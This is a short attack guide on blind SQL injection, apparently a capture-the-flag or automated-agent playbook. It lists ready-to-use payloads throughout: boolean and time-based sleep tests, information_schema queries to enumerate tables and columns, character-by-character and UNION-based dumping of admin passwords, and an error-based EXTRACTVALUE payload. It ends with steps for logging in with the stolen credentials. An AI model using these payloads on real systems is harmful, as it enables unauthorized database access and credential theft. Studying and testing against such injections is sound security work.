# Attack Guide: Blind SQL Injection
Tags: blind_sqli, blind sql injection, boolean blind, time-based blind

## Strategy
1. Find the injection point (search, filter, category, or login form).
2. Test true vs false conditions — page content or length should differ.
3. No visible difference? Try time-based sleep to confirm.
4. Once confirmed: follow the STEP-BY-STEP EXTRACTION below.

## Step 1: Confirm Injection
- Send true: ' OR 1=1 -- and false: ' OR 1=2 --
- If page differs → boolean-based blind confirmed.
- Alternative: ' AND SLEEP(3) -- (if response delays ~3s → time-based confirmed).

## Step 2: Find Table Names
- ' AND SUBSTRING((SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()),1,1)='a' --
- Or use UNION if possible: ' UNION SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database() --
- Common table names to try directly: users, admins, accounts, credentials, flags, secrets

## Step 3: Find Column Names  
- ' AND SUBSTRING((SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='admins'),1,1)='u' --
- Or UNION: ' UNION SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='admins' --
- Common columns: username, password, email, flag, secret, token, admin

## Step 4: Extract Data
For boolean blind, extract character by character:
- ' AND SUBSTRING((SELECT password FROM admins LIMIT 1),1,1)='a' --
- ' AND SUBSTRING((SELECT password FROM admins LIMIT 1),1,1)>'m' -- (binary search: faster)
- Iterate position: ,1,1) then ,2,1) then ,3,1) etc.

For UNION-based (if visible):
- ' UNION SELECT username,password FROM admins --
- ' UNION SELECT 1,GROUP_CONCAT(username,0x3a,password) FROM admins --

## Step 5: Use Extracted Credentials
- Login with the dumped admin username:password at /admin or the login form.
- The flag is usually displayed after admin login.

## Practical Note
Boolean blind extraction across 30 attempts is slow. Prioritize:
1. Try UNION SELECT first (fastest if it works).
2. Try error-based extraction: ' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT password FROM admins))) --
3. Only fall back to boolean blind character-by-character as last resort.
4. Use binary search (> comparison) to halve the attempts per character.
